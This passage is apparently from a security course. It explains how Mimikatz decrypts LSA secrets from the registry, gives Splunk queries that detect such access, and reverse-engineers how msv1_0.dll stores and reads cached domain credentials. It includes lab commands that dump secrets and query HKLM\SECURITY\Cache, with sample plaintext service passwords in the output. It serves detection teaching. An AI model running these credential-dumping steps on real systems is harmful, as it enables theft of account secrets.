When Mimikatz reads secrets from the live registry, it opens `HKLM\SYSTEM` and derives the system key (see the logic around [line 221](https://github.com/gentilkiwi/mimikatz/blob/master/mimikatz/modules/kuhl_m_lsadump.c#L221)).

```cpp
if(kull_m_registry_open(KULL_M_REGISTRY_TYPE_OWN, NULL, FALSE, &hSystem))
{
    if(kull_m_registry_RegOpenKeyEx(hSystem, HKEY_LOCAL_MACHINE, L"SYSTEM", 0, KEY_READ, &hSystemBase))
    {
        if(kuhl_m_lsadump_getComputerAndSyskey(hSystem, hSystemBase, sysKey))
        {

# <SNIP>
```

After the system key is recovered, Mimikatz calls `kuhl_m_lsadump_getLsaKeyAndSecrets` (see [line 229](https://github.com/gentilkiwi/mimikatz/blob/master/mimikatz/modules/kuhl_m_lsadump.c#L229)) to retrieve and decrypt the LSA key material, which is then used to decrypt individual secrets.

```cpp
if(kull_m_registry_open(KULL_M_REGISTRY_TYPE_OWN, NULL, FALSE, &hSystem))
{
	if(kull_m_registry_RegOpenKeyEx(hSystem, HKEY_LOCAL_MACHINE, L"SYSTEM", 0, KEY_READ, &hSystemBase))
	{
		if(kuhl_m_lsadump_getComputerAndSyskey(hSystem, hSystemBase, sysKey))
		{
			if(kull_m_registry_RegOpenKeyEx(hSystem, HKEY_LOCAL_MACHINE, L"SECURITY", 0, KEY_READ, &hSecurityBase))
			{
				kuhl_m_lsadump_getLsaKeyAndSecrets(hSystem, hSecurityBase, hSystem, hSystemBase, sysKey, secretsOrCache, &cacheData);
				kull_m_registry_RegCloseKey(hSystem, hSecurityBase);
			}
			else PRINT_ERROR_AUTO(L"kull_m_registry_RegOpenKeyEx (SECURITY)");
		}
		kull_m_registry_RegCloseKey(hSystem, hSystemBase);
	}
	kull_m_registry_close(hSystem);
}
```

First, [kuhl_m_lsadump_getLsaKeyAndSecrets](https://github.com/gentilkiwi/mimikatz/blob/0c611b1445b22327fcc7defab2c09b63b4f59804/mimikatz/modules/kuhl_m_lsadump.c#L600) queries the `SECURITY\Policy` key. It reads [PolDnDDN](https://github.com/gentilkiwi/mimikatz/blob/0c611b1445b22327fcc7defab2c09b63b4f59804/mimikatz/modules/kuhl_m_lsadump.c#L621), which contains the domain FQDN, and it reads [PolRevision](https://github.com/gentilkiwi/mimikatz/blob/0c611b1445b22327fcc7defab2c09b63b4f59804/mimikatz/modules/kuhl_m_lsadump.c#L630) to decide [whether to use `PolEKList` or `PolSecretEncryptionKey`](https://github.com/gentilkiwi/mimikatz/blob/0c611b1445b22327fcc7defab2c09b63b4f59804/mimikatz/modules/kuhl_m_lsadump.c#L633) when decrypting the LSA secret key. This is conceptually the same branching used by `secretsdump.py`, where newer systems store key material in `PolEKList`.

```cpp
if(kull_m_registry_RegOpenKeyEx(hSecurity, hSecurityBase, L"Policy", 0, KEY_READ, &hPolicy))
{
	kprintf(L"\n");
	kuhl_m_lsadump_getSids(hSecurity, hPolicy, L"Ac", L"Local");
	kuhl_m_lsadump_getSids(hSecurity, hPolicy, L"Pr", L"Domain");

	if(kull_m_registry_OpenAndQueryWithAlloc(hSecurity, hPolicy, L"PolDnDDN", NULL, NULL, &buffer, NULL))
	{
		uString.Length = ((PUSHORT) buffer);
		uString.MaximumLength = ((PUSHORT) buffer);
		uString.Buffer = (PWSTR) ((PBYTE) buffer + *(PDWORD) ((PBYTE) buffer + 2*sizeof(USHORT)));
		kprintf(L"Domain FQDN : %wZ\n", &uString);
		LocalFree(buffer);
	}

	if(kull_m_registry_OpenAndQueryWithAlloc(hSecurity, hPolicy, L"PolRevision", NULL, NULL, (LPVOID *) &pPolRevision, NULL))
	{
		kprintf(L"\nPolicy subsystem is : %hu.%hu\n", pPolRevision->Major, pPolRevision->Minor);
		if(kull_m_registry_OpenAndQueryWithAlloc(hSecurity, hPolicy, (pPolRevision->Minor > 9) ? L"PolEKList" : L"PolSecretEncryptionKey", NULL, NULL, &buffer, &szNeeded))
		{
			if(pPolRevision->Minor > 9) // NT 6
			{
				if(kuhl_m_lsadump_sec_aes256((PNT6_HARD_SECRET) buffer, szNeeded, NULL, sysKey))
				{
					if(nt6keysStream = (PNT6_SYSTEM_KEYS) LocalAlloc(LPTR, ((PNT6_HARD_SECRET) buffer)->clearSecret.SecretSize))
					{
						RtlCopyMemory(nt6keysStream, ((PNT6_HARD_SECRET) buffer)->clearSecret.Secret, ((PNT6_HARD_SECRET) buffer)->clearSecret.SecretSize);
						kprintf(L"LSA Key(s) : %u, default ", nt6keysStream->nbKeys); kull_m_string_displayGUID(&nt6keysStream->CurrentKeyID); kprintf(L"\n");
						for(i = 0, offset = 0; i < nt6keysStream->nbKeys; i++, offset += FIELD_OFFSET(NT6_SYSTEM_KEY, Key) + nt6key->KeySize)
						{
							nt6key = (PNT6_SYSTEM_KEY) ((PBYTE) nt6keysStream->Keys + offset);
							kprintf(L"  [%02u] ", i); kull_m_string_displayGUID(&nt6key->KeyId); kprintf(L" "); kull_m_string_wprintf_hex(nt6key->Key, nt6key->KeySize, 0); kprintf(L"\n");
						}
					}
				}
			}
```

Once `kuhl_m_lsadump_getLsaKeyAndSecrets` has decrypted the LSA key material, it calls [kuhl_m_lsadump_getSecrets](https://github.com/gentilkiwi/mimikatz/blob/0c611b1445b22327fcc7defab2c09b63b4f59804/mimikatz/modules/kuhl_m_lsadump.c#L678) to enumerate and decrypt the configured secrets.

```cpp
// <SNIP>

if(nt6keysStream || nt5key)
{
	if(secretsOrCache)
		kuhl_m_lsadump_getSecrets(hSecurity, hPolicy, hSystem, hSystemBase, nt6keysStream, nt5key);
	else
		kuhl_m_lsadump_getNLKMSecretAndCache(hSecurity, hPolicy, hSecurityBase, nt6keysStream, nt5key, pCacheData);
}
kull_m_registry_RegCloseKey(hSecurity, hPolicy);

// <SNIP>
```

Finally, [kuhl_m_lsadump_getSecrets](https://github.com/gentilkiwi/mimikatz/blob/0c611b1445b22327fcc7defab2c09b63b4f59804/mimikatz/modules/kuhl_m_lsadump.c#L693) enumerates each subkey under `HKLM\SECURITY\Policy\Secrets`. For every secret, it attempts to decrypt both the current value (`CurrVal`) and the previous value (`OldVal`). If the secret name begins with `_SC_`, it also resolves the corresponding Windows service information to provide additional context about the account that owns the secret.

```cpp
BOOL kuhl_m_lsadump_getSecrets(IN PKULL_M_REGISTRY_HANDLE hSecurity, IN HKEY hPolicyBase, IN PKULL_M_REGISTRY_HANDLE hSystem, IN HKEY hSystemBase, PNT6_SYSTEM_KEYS lsaKeysStream, PNT5_SYSTEM_KEY lsaKeyUnique)
{
	BOOL status = FALSE;
	HKEY hSecrets, hSecret, hCurrentControlSet, hServiceBase;
	DWORD i, nbSubKeys, szMaxSubKeyLen, szSecretName, szSecret;
	PVOID pSecret;
	wchar_t * secretName;

	if(kull_m_registry_RegOpenKeyEx(hSecurity, hPolicyBase, L"Secrets", 0, KEY_READ, &hSecrets))
	{
		if(kuhl_m_lsadump_getCurrentControlSet(hSystem, hSystemBase, &hCurrentControlSet))
		{
			if(kull_m_registry_RegOpenKeyEx(hSystem, hCurrentControlSet, L"services", 0, KEY_READ, &hServiceBase))
			{
				if(kull_m_registry_RegQueryInfoKey(hSecurity, hSecrets, NULL, NULL, NULL, &nbSubKeys, &szMaxSubKeyLen, NULL, NULL, NULL, NULL, NULL, NULL))
				{
					szMaxSubKeyLen++;
					if(secretName = (wchar_t *) LocalAlloc(LPTR, (szMaxSubKeyLen + 1) * sizeof(wchar_t)))
					{
						for(i = 0; i < nbSubKeys; i++)
						{
							szSecretName = szMaxSubKeyLen;
							if(kull_m_registry_RegEnumKeyEx(hSecurity, hSecrets, i, secretName, &szSecretName, NULL, NULL, NULL, NULL))
							{
								kprintf(L"\nSecret  : %s", secretName);

								if(_wcsnicmp(secretName, L"_SC_", 4) == 0)
									kuhl_m_lsadump_getInfosFromServiceName(hSystem, hServiceBase, secretName + 4);

								if(kull_m_registry_RegOpenKeyEx(hSecurity, hSecrets, secretName, 0, KEY_READ, &hSecret))
								{
									if(kuhl_m_lsadump_decryptSecret(hSecurity, hSecret, L"CurrVal", lsaKeysStream, lsaKeyUnique, &pSecret, &szSecret))
									{
										kuhl_m_lsadump_candidateSecret(szSecret, pSecret, L"\ncur/", secretName);
										LocalFree(pSecret);
									}
									if(kuhl_m_lsadump_decryptSecret(hSecurity, hSecret, L"OldVal", lsaKeysStream, lsaKeyUnique, &pSecret, &szSecret))
									{
										kuhl_m_lsadump_candidateSecret(szSecret, pSecret, L"\nold/", secretName);
										LocalFree(pSecret);
									}
```

---
## Detecting Attacks on LSA Secrets

<u>Within the test VM, the compiled sample program and related tools are available at the following path:</u>

- **splunk.exe**: `C:\Program Files\Splunk\bin\splunk.exe`

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The Splunk daemon can be started with the command <code>"C:\Program Files\Splunk\bin\splunk.exe" start</code>.
    </div>
</div>

---
Based on analysis of Impacket `secretsdump.py` and `mimikatz`, we can build several detections around Windows Security `EventCode=4663` and `EventCode=4656`. In this context, `4663` is generally the more reliable event because it records successful access to audited objects, while `4656` captures handle requests and can still provide useful context when it is generated. This detection approach requires enabling the **Registry Audit** subcategory and applying the appropriate auditing ACLs to the relevant registry keys. This can be enabled with `auditpol` as follows.

```shell
C:\> auditpol /set /subcategory:"Registry" /success:enable /failure:enable
The command was successfully executed.
```

It is also worth monitoring access to the `SYSTEM` and `SECURITY` hives, since they can be dumped and later used to extract LSA secrets offline.

To test LSA secrets dumping with `mimikatz`, run the following command:

```shell
mimikatz # lsadump::secrets
Domain : DC01
SysKey : e1506c987358acb070a8381b09ec0ec4

Local name : DC01 ( S-1-5-21-1024661597-1383920694-2046359202 )
Domain name : CORP ( S-1-5-21-1635562852-2158749973-1976742013 )
Domain FQDN : corp.local

Policy subsystem is : 1.18
LSA Key(s) : 1, default {8fd7cf6a-086d-beea-06e1-a7220c6210fe}
   {8fd7cf6a-086d-beea-06e1-a7220c6210fe} 26f10231135fce94d3fc739a6f81885e4291abd5c1492c3b2bfd5146acfe7ba5

<SNIP>

Secret  : _SC_Splunkd / service 'Splunkd' with username : .\svc-splunk
cur/text: Splunk@2024!
old/text: Passw0rd!
```

The following detection looks for Windows Security events associated with registry access to LSA secrets using both `EventCode=4656` and `EventCode=4663`. Here, `4656` captures attempts to obtain a handle to the target registry object, while `4663` records actual access to the audited object. The query also excludes `C:\Windows\System32\lsass.exe` to help highlight non-LSASS processes interacting with the LSA secrets registry path.

```spl
index=main source="WinEventLog:Security" (EventCode=4656 OR EventCode=4663) TaskCategory=Registry Object_Name="\\REGISTRY\\MACHINE\\SECURITY\\Policy\\Secrets*" Process_Name!="C:\\Windows\\System32\\lsass.exe"
| table _time, EventCode, ComputerName, Account_Name, Process_ID, Process_Name, Access_Mask, Object_Name
```

![](images/module-342-037.png)

Another useful detection is to monitor access to `PolSecretEncryptionKey` and `PolEKList`. These registry values store the encrypted LSA secrets key, which is required to decrypt LSA secret data.

```spl
index=main source="WinEventLog:Security" (EventCode=4656 OR EventCode=4663) TaskCategory=Registry (Object_Name="\\REGISTRY\\MACHINE\\SECURITY\\Policy\\PolSecretEncryptionKey" OR Object_Name="\\REGISTRY\\MACHINE\\SECURITY\\Policy\\PolEKList")
| table _time, EventCode, ComputerName, Account_Name, Process_ID, Process_Name, Access_Mask, Object_Name
```

![](images/module-342-038.png)

You can also detect activity related to the LSA system key, since material derived from it is used to decrypt the LSA secrets key. The following query looks for access to LSA-related registry keys under `\REGISTRY\MACHINE\SYSTEM\*ControlSet*\Lsa*` and matches common value names typically accessed during extraction.

```spl
index=main source="WinEventLog:Security" (EventCode=4656 OR EventCode=4663) TaskCategory=Registry Object_Name="\\REGISTRY\\MACHINE\\SYSTEM\\*ControlSet*\\Lsa*" AND Object_Name IN ("*Data*","*Skew1*","*JD*","*GBG*")
| table _time, EventCode, ComputerName, Account_Name, Process_ID, Process_Name, Access_Mask, Object_Name
```

![](images/module-342-039.png)


# Cached Domain Credentials
---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">For this section, you will need the <code>ACADEMY-CATA-CREDACCESS1</code> machine. Scroll to the bottom of the section and click on "<code>Click here to spawn the target system!</code>". Then, RDP into the target IP using the provided credentials. Most of the actions and commands covered from this point through the end of the section can be replicated on the target system, providing a more complete understanding of the topics presented.</p>
    </div>
</div>

<u>On the test VM, you can find the compiled sample program and tools at the following path:</u>

- **msv1_0.dll.i64**: `C:\Users\Administrator\Desktop\Reversing\msv1_0.dll.i64`

---

Windows domain-joined workstations [can cache domain logon credentials locally](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2012-r2-and-2012/hh994565(v=ws.11)) so that previously authenticated domain users can still sign in when a Domain Controller is unavailable, for example, during network outages or while off-site. This feature stores a **cached verifier** for recent domain logons under the `HKLM\SECURITY\Cache` registry key (typically `NL$1`, `NL$2`, and so on). These entries are protected using the `NL$KM` secret key managed by the Local Security Authority (LSA). The number of cached logons retained is controlled by the **Interactive logon: Number of previous logons to cache (in case a domain controller is not available)** policy (`cachedlogonscount`).

![](images/module-342-040.png)

```shell
C:\Windows\system32>reg query "HKLM\SECURITY\Cache" /v "NL$1"

HKEY_LOCAL_MACHINE\SECURITY\Cache
    NL$1    REG_BINARY    1A0010001A0000000000000000000000F40100000102000005000000100018003BF6A1037BD3DC01040001000200000001000A0030000000100000001C003800318E60D87694B93B6419AFCA76320C1B7C7B6D6C6483282FDBB7B79332B05CA076CCCA905321EC59D8574567B38A<SNIP>


C:\Windows\system32>reg query "HKLM\SECURITY\Cache" /v "NL$2"

HKEY_LOCAL_MACHINE\SECURITY\Cache
    NL$2    REG_BINARY    08001000080018000000000000000000EA03000001020000010000001000180027B84E6BF8D3DC01040001000100000001000A0010000000100000001C0026003BD70B07574681669BB27A777309307C9439FA82A3EFD54C49F1976A204CB19487405B00B772A15E37E690A50A58<SNIP>

HKEY_LOCAL_MACHINE\SECURITY\Cache
    NL$3    REG_BINARY    0C0010000C0000000000000000000000540400000102000001000000100018004B87CE42F6D3DC01040001000100000001000A0010000000100000001C002200AE5D76399DA3E499A3B36FF24C82EE25E524E18637FC431E9F37FF64C841CE54A33DF1BADACAEDD9DB8D1B73BFF8<SNIP>
```

The cached logon count can be displayed using the following PowerShell command:

```powershell
PS C:\Users\Administrator> Get-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" -Name CachedLogonsCount


CachedLogonsCount : 10
PSPath            : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon
PSParentPath      : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion
PSChildName       : Winlogon
PSDrive           : HKLM
PSProvider        : Microsoft.PowerShell.Core\Registry
```

---
## Cached Domain Credentials Internals - `msv1_0.dll`

`LsaApCallPackage` is the **MSV1_0 authentication package entry point** that LSASS invokes when a caller uses [LsaCallAuthenticationPackage](https://learn.microsoft.com/en-us/windows/win32/api/ntsecapi/nf-ntsecapi-lsacallauthenticationpackage) to send a request buffer to MSV1_0. In that context, `LsaApCallPackage` validates the submitted message and **dispatches it to the correct MSV1_0 handler** based on the request opcode. This behavior matches the contract documented by Microsoft under [LSA_AP_CALL_PACKAGE](https://learn.microsoft.com/en-us/windows/win32/api/ntsecpkg/nc-ntsecpkg-lsa_ap_call_package).

```cpp
LSA_AP_CALL_PACKAGE LsaApCallPackage;

NTSTATUS LsaApCallPackage(
  [in]  PLSA_CLIENT_REQUEST ClientRequest,
  [in]  PVOID ProtocolSubmitBuffer,
  [in]  PVOID ClientBufferBase,
  [in]  ULONG SubmitBufferLength,
  [out] PVOID *ProtocolReturnBuffer,
  [out] PULONG ReturnBufferLength,
  [out] PNTSTATUS ProtocolStatus
)
{...}
```

If you review the ProcMon boot logging output, you can correlate these internal calls with registry activity during startup.

In the next section, we will focus on cached-credential internals, including how they are created and encrypted when `LsaApCallPackage` is invoked for this purpose.

Based on the first DWORD of `ProtocolSubmitBuffer` (one of the parameters passed to `LsaApCallPackage`), the function remaps the opcode into an index (`v11`) and dispatches to the appropriate handler. The handler table is stored in `MspCallPackageDispatch`.

```cpp
__int64 __fastcall LsaApCallPackage(
        __int64 ClientRequest,
        unsigned int *ProtocolSubmitBuffer,
        __int64 ClientBufferBase,
        unsigned int SubmitBufferLength,
        _QWORD *ProtocolReturnBuffer,
        _DWORD *ReturnBufferLength,
        _DWORD *ProtocolStatus)
{
  
        // <SNIP>
      
      *ProtocolReturnBuffer = 0i64;
      *ReturnBufferLength = 0;
      return (*(&MspCallPackageDispatch + v11))(
               ClientRequest,
               (int)ProtocolSubmitBuffer,
               ClientBufferBase,
               SubmitBufferLength,
               (__int64)ProtocolReturnBuffer,
               (__int64)ReturnBufferLength,
               (__int64)ProtocolStatus);
    }
    if ( v11 < 0x19 )
      goto LABEL_4;
  }
  return 0xC000000Di64;   // STATUS_INVALID_PARAMETER
}
```

`MspCallPackageDispatch` is a dispatch table (an array of function pointers) used by the MSV1_0 authentication package to route requests received through `LsaApCallPackage`.

If the first DWORD of `ProtocolSubmitBuffer` equals `1026`, the code remaps it so that `v11 = 22` before dispatch. This causes the corresponding callback to be invoked. Index `22` maps to `MspLm20CacheLogon` in the dispatch table.

```text
.rdata:000000018006D520 MspCallPackageDispatch dq offset MspLm20Challenge
.rdata:000000018006D520                                         ; DATA XREF: LsaApCallPackage+AC↑o
.rdata:000000018006D520                                         ; LsaApCallPackageUntrusted+158↑o
.rdata:000000018006D528                 dq offset MspLm20GetChallengeResponse
.rdata:000000018006D530                 dq offset MspLm20EnumUsers
.rdata:000000018006D538                 dq offset MspLm20GetUserInfo
.rdata:000000018006D540                 dq offset MspLm20ReLogonUsers
.rdata:000000018006D548                 dq offset MspLm20ChangePassword
.rdata:000000018006D550                 dq offset MspLm20ChangePassword
.rdata:000000018006D558                 dq offset MspLm20GenericPassthrough
.rdata:000000018006D560                 dq offset MspLm20CacheLogon
.rdata:000000018006D568                 dq offset MspNtSubAuth
.rdata:000000018006D570                 dq offset MspNtDeriveCredential
.rdata:000000018006D578                 dq offset MspLm20CacheLookup
.rdata:000000018006D580                 dq offset MspSetProcessOption
.rdata:000000018006D588                 dq offset MspConfigLocalAliases
.rdata:000000018006D590                 dq offset MspLm20ClearCachedCredentials
.rdata:000000018006D598                 dq offset MspLookupToken
.rdata:000000018006D5A0                 dq offset MspValidateAuth
.rdata:000000018006D5A8                 dq offset MspLm20CacheLookup
.rdata:000000018006D5B0                 dq offset MspGetCredentialKey
.rdata:000000018006D5B8                 dq offset MspSetThreadOption
.rdata:000000018006D5C0                 dq offset MspDecryptDpapiMasterKey
.rdata:000000018006D5C8                 dq offset MspGetStrongCredentialKey
.rdata:000000018006D5D0                 dq offset MspTransferCreds
.rdata:000000018006D5D8                 dq offset MspProvisionTbal
.rdata:000000018006D5E0                 dq offset MspDeleteTbalSecrets
```

By configuring ProcMon (boot logging) to capture registry activity during process startup, you can trace `lsass.exe` interacting with the cached-credential registry values. For example, you can see `lsass.exe` setting a value under `HKLM\SECURITY\Cache\NL$1`.

![](images/module-342-042.png)

If you inspect the call stack for the `RegSetValue` operation, you can see that `MspLm20CacheLogon` in `msv1_0.dll` is invoked after `lsasrv.dll` calls `LsaCallAuthenticationPackage` for the `MSV1_0` authentication package.

![](images/module-342-041.png)

`MspLm20CacheLogon` is an LSA `CallPackage` handler used to manage cached logon credentials. It first validates that the request is permitted (caller context and the expected input size/format), then uses a flag field to choose between three high-level actions: delete an existing cached entry, disable an optimized logon mode for the target identity, or add or update a cached entry by assembling the provided data into a consistent structure and then passing it to `NlpAddCacheEntry`.

```cpp
__int64 __fastcall MspLm20CacheLogon(
        __int64 ClientRequest,
        __int64 ProtocolSubmitBuffer,
        __int64 ClientBufferBase,
        unsigned int SubmitBufferLength,
        int ProtocolReturnBuffer,
        int ReturnBufferSize,
        int *ProtocolStatus)
{
    // <SNIP>

          v13 = NlpAddCacheEntry((struct _NETLOGON_INTERACTIVE_INFO *)v12, v25, v7, v11, v10, v22, v21, v9);
        }
        goto LABEL_31;

    // <SNIP>
}
```

`NlpAddCacheEntry` is the high-level routine responsible for creating or refreshing a user's cached logon record so Windows can support offline authentication when the Domain Controller is unreachable.

```cpp
__int64 __fastcall NlpAddCacheEntry(
        struct _NETLOGON_INTERACTIVE_INFO *a1,
        PSID *a2,
        __int64 a3,
        unsigned __int8 *a4,
        int a5,
        _DWORD *a6,
        unsigned int a7,
        char a8)
{
 
 // <SNIP>
```

Now, let's look more closely at what this function does, how it retrieves the user's credential material, and how it pushes the resulting cached entry into the registry.

First, the function performs an important policy decision. If `(a8 & 1) == 0`, it enforces SAM-related constraints. It ensures that the SAM is initialized (calling `NlSamInitialize(a1)` once, if needed), then performs SID comparisons using `RtlEqualSid`. Specifically, it compares `NlpSamDomainId` against `a2` and also compares `NlpSamLocalDomainId` against `a2` if `NlpSamLocalDomainId` exists. If either comparison matches, it returns success immediately. In other words, in this mode, if the target SID corresponds to the SAM domain SID (or the local domain SID), the function refuses to add or update the cache entry.

```cpp
// <SNIP>

if ( (a8 & 1) == 0 )
{
  if ( !NlpSamInitialized )
  {
    AccountNamesInCacheEntry = NlSamInitialize(a1);
    if ( AccountNamesInCacheEntry < 0 )
      goto LABEL_57;
  }
  if ( RtlEqualSid(NlpSamDomainId, a2) ||
       NlpSamLocalDomainId && RtlEqualSid(NlpSamLocalDomainId, a2) )
    return 0i64;
}

// <SNIP>
```

The intent of this block is to avoid creating cached-logon entries for accounts that belong to the local machine's SAM domain, because cached domain credentials (`NL$*`) are intended for domain-backed logons.

Next, the function checks whether domain credential caching is enabled. It acquires a shared lock on `NlpLogonCacheCritSec`, then checks `HIDWORD(NlpCacheControl)`. If that value is zero, caching is treated as disabled, the lock is released, and the function returns success without writing anything.

```cpp
// <SNIP>

RtlAcquireResourceShared(&NlpLogonCacheCritSec, 1u);
if ( !HIDWORD(NlpCacheControl) )
{
  RtlReleaseResource(&NlpLogonCacheCritSec);
  return 0i64;
}

// <SNIP>
```

The function then builds the candidate cache entry. It constructs a fresh `_LOGON_CACHE_ENTRY` for the current identity and domain using `NlpBuildCacheEntry`, producing a pointer (`v25`) and a serialized size (`Size`). If building fails, the rest of the pipeline (verifier derivation, lookup, compare, encrypt, write) does not run.

```cpp
AccountNamesInCacheEntry = NlpBuildCacheEntry(
  &a1->Identity.LogonDomainName,
  a4,
  (__int64)&v25,
  (__int64)&Size);

if ( AccountNamesInCacheEntry >= 0 )
{
  ...
}
```

Then, it constructs the cache verifier. The function populates the verifier field inside the candidate entry at `(char*)v25 + 96`. If `a6` is present, it validates the supplemental credential format (`a7 >= 0xC` and `*a6 == -65535`), converts it into a "secrets wrapper" (`v32`) via the CredIso API, and hashes that wrapper into the verifier using an iteration count (`NlpIterationCount`, forced to `1` if a flag bit in the entry indicates so). If `a6` is absent, it hashes the plaintext NT OWF (`a1->NtOwfPassword`) into the verifier via `MsvpMakeSecretPasswordNT5`, again with the same iteration count override.

```cpp
if ( a6 )
{
  memset_0(v32, 0, sizeof(v32));
  if ( a7 < 0xC || *a6 != -65535 )
  {
    DbgPrint("Bad supplemental credential - failing to add cache entry");
    AccountNamesInCacheEntry = -1073741811;
    goto LABEL_56;
  }

  v16 = (... + 136)(LocalhostNtLmCredIsoObj::IsoObj, a6, v32);
  if ( v16 < 0 ) goto LABEL_56;

  // Hash wrapper -> verifier at v25+96
  v17 = NlpIterationCount;
  if ( (*((_BYTE *)v25 + 140) & 8) != 0 )
    v17 = 1i64;

  v18 = (... + 80)(LocalhostNtLmCredIsoObj::IsoObj, a2 + 6, v32, v17, (char *)v25 + 96);
  if ( v18 < 0 ) goto LABEL_56;
}
else
{
  v14 = NlpIterationCount;
  if ( (*((_BYTE *)v25 + 140) & 8) != 0 )
    v14 = 1i64;

  SecretPasswordNT5 = MsvpMakeSecretPasswordNT5(a2 + 6, &a1->NtOwfPassword, v14, (char *)v25 + 96);
  if ( SecretPasswordNT5 < 0 ) goto LABEL_56;
}
```

The function then looks up any existing entry, compares it, and then encrypts and writes it. It reads an existing cache entry for the identity (first by domain and username and later by extracted account name forms) using `NlpReadCacheEntry`, producing an existing candidate (`v11 = v28`). If an entry exists, it compares the new and old entries via `NlpCompareCacheEntry(v25, Size, v11, v26)`. On the write path, it encrypts the new entry (`NlpEncryptCacheEntry`), upgrades the lock to exclusive (`RtlConvertSharedToExclusive`), and then writes it (`NlpWriteCacheEntry`).

```cpp
AccountNamesInCacheEntry = NlpReadCacheEntry(
  &a1->Identity.LogonDomainName,
  &a1->Identity.UserName,
  v19,
  &v27,
  &v28,
  &v26);

if ( AccountNamesInCacheEntry >= 0 )
  v11 = v28;

// Later: alternate lookup by extracted names
AccountNamesInCacheEntry = NlpGetAccountNamesInCacheEntry(v25, &v30, &v31, 0i64, 0i64);
v20 = NlpReadCacheEntry(&v31, &v30, 0, &v27, &v28, &v26);
v11 = (v20 < 0) ? 0i64 : v28;

if ( v11 )
{
  if ( NlpCompareCacheEntry(v25, Size, v11, v26) )
    /* <SNIP> */;
}

AccountNamesInCacheEntry = NlpEncryptCacheEntry(v25, Size);
if ( AccountNamesInCacheEntry >= 0 )
{
  RtlConvertSharedToExclusive(&NlpLogonCacheCritSec);
  v21 = v27;
  AccountNamesInCacheEntry = NlpWriteCacheEntry(v27, v25, Size);
  if ( AccountNamesInCacheEntry >= 0 )
  {
    NlpAddEntryToActiveList(v21);
    NlpDisableExpiredCacheEntries(v21, a1, (struct _NETLOGON_VALIDATION_SAM_INFO4 *)a2);
    if ( v29 )
      NlpMarkUserSidAsUpdated(a1, a2, v29);
  }
}
```

`NlpWriteCacheEntry` persists a single cached-credential (cached logon) slot to the registry. It takes the slot index `a1`, uses `NlpMakeCacheEntryName` to build the corresponding value name, then writes the cache entry blob (`a2`, length `a3`) into the already-open cache registry key referenced by `NlpCacheHandle` by calling `NtSetValueKey` with type `3` (REG_BINARY).

```cpp
NTSTATUS __fastcall NlpWriteCacheEntry(unsigned int a1, struct _LOGON_CACHE_ENTRY *a2, ULONG a3)
{

  // <SNIP>

  __int64 v10; // [rsp+40h] [rbp-68h] BYREF

  *(_DWORD *)&ValueName.Length = 0x200000;
  ValueName.Buffer = (PWSTR)&v10;
  NlpMakeCacheEntryName(a1, &ValueName);
  
  // <SNIP>

  return NtSetValueKey(NlpCacheHandle, &ValueName, 0, 3u, a2, a3);
}
```

`NlpMakeCacheEntryName` builds the registry value name for a cached-credential slot by clearing the output `UNICODE_STRING`, appending the prefix `L"NL$"`, converting `(a1 + 1)` to a base-10 Unicode string, and appending it. As a result, index `0` becomes `NL$1`, index `1` becomes `NL$2`, and so on.

```cpp
void __fastcall NlpMakeCacheEntryName(int a1, struct _UNICODE_STRING *a2)
{
  _UNICODE_STRING String; // [rsp+20h] [rbp-48h] BYREF
  char v5; // [rsp+30h] [rbp-38h] BYREF

  a2->Length = 0;
  RtlAppendUnicodeToString(a2, (PCWSTR)L"NL$");
  *(_DWORD *)&String.Length = 0x100000;
  String.Buffer = (PWSTR)&v5;
  RtlIntegerToUnicodeString(a1 + 1, 0xAu, &String);
  RtlAppendUnicodeStringToString(a2, &String);
}
```

### Cached Credentials Retrieval - `LsaApLogonUserEx2`

`LsaApLogonUserEx2` is the authentication package entry point used by the LSA to process a logon request, validate the supplied credentials, and return the resulting logon session data back to LSASS. It follows the template defined by [LSA_AP_LOGON_USER_EX2](https://learn.microsoft.com/en-us/windows/win32/api/ntsecpkg/nc-ntsecpkg-lsa_ap_logon_user_ex2).

The decision to pull credentials from cached domain credentials is primarily made at two points inside `LsaApLogonUserEx2`. If `LogonType == CachedInteractive`, the function sets a marker (`v359 = 1`) and remaps the logon type to `Interactive`. This explicitly indicates that the attempt is an offline or cached logon.

```cpp
__int64 __fastcall LsaApLogonUserEx2(
        __int64 ClientRequest,
        enum _SECURITY_LOGON_TYPE LogonType,
        unsigned int *ProtocolSubmitBuffer,
        unsigned __int64 ClientBufferBase,
        unsigned int SubmitBufferSize,
        _QWORD *ProfileBuffer,
        __int64 ProfileBufferSize,
        LUID *LogonId,
        NTSTATUS *SubStatus,
        int *TokenInformationType,
        _QWORD *TokenInformation,
        __int64 *AccountName,
        __int64 *AuthenticatingAuthority,
        PUNICODE_STRING *MachineName,
        struct _SECPKG_PRIMARY_CRED *PrimaryCredentials,
        unsigned __int8 **SupplementalCredentials)
{

// <SNIP>


 if ( v334 == CachedInteractive )
  {
    v359 = 1;
    v321 = 0;
    v334 = Interactive;
  }

// <SNIP>
```

Later, when the function determines that the failure is compatible with an offline fallback and that policy allows it, it calls `NlpGetCacheEntry` (around line 2481 in the decompilation output).

```cpp
// <SNIP>

    if ( (int)NlpGetCacheEntry(
                (struct PVOID *)Authentication,
                0,
                (__int64)&hMem,
                (__int64)CacheEntryResult,
                (__int64)v374,
                (size_t)&v379,
                (unsigned int)&v373) < 0 )

// <SNIP>
```

`NlpGetCacheEntry` calls `NlpReadCacheEntry`, which calls `NlpReadCacheEntryByIndex`, which calls `NlpMakeCacheEntryName` to format the registry value name correctly (as shown earlier) before calling `NtQueryValueKey` to retrieve the encrypted cached-entry blobs.

Internally, `NlpReadCacheEntry` also performs the decryption of the retrieved blobs using `NlpDecryptCacheEntry`:

```cpp
__int64 __fastcall NlpReadCacheEntry(
        struct PVOID *a1,
        struct PVOID *a2,
        unsigned int a3,
        unsigned int *a4,
        struct _LOGON_CACHE_ENTRY **a5,
        unsigned int *a6)
{

// <SNIP>

     do
    {
      CacheEntryByIndex = NlpReadCacheEntryByIndex((unsigned int)Flink.Blink, a5, a6);
      if ( CacheEntryByIndex < 0 )
        break;
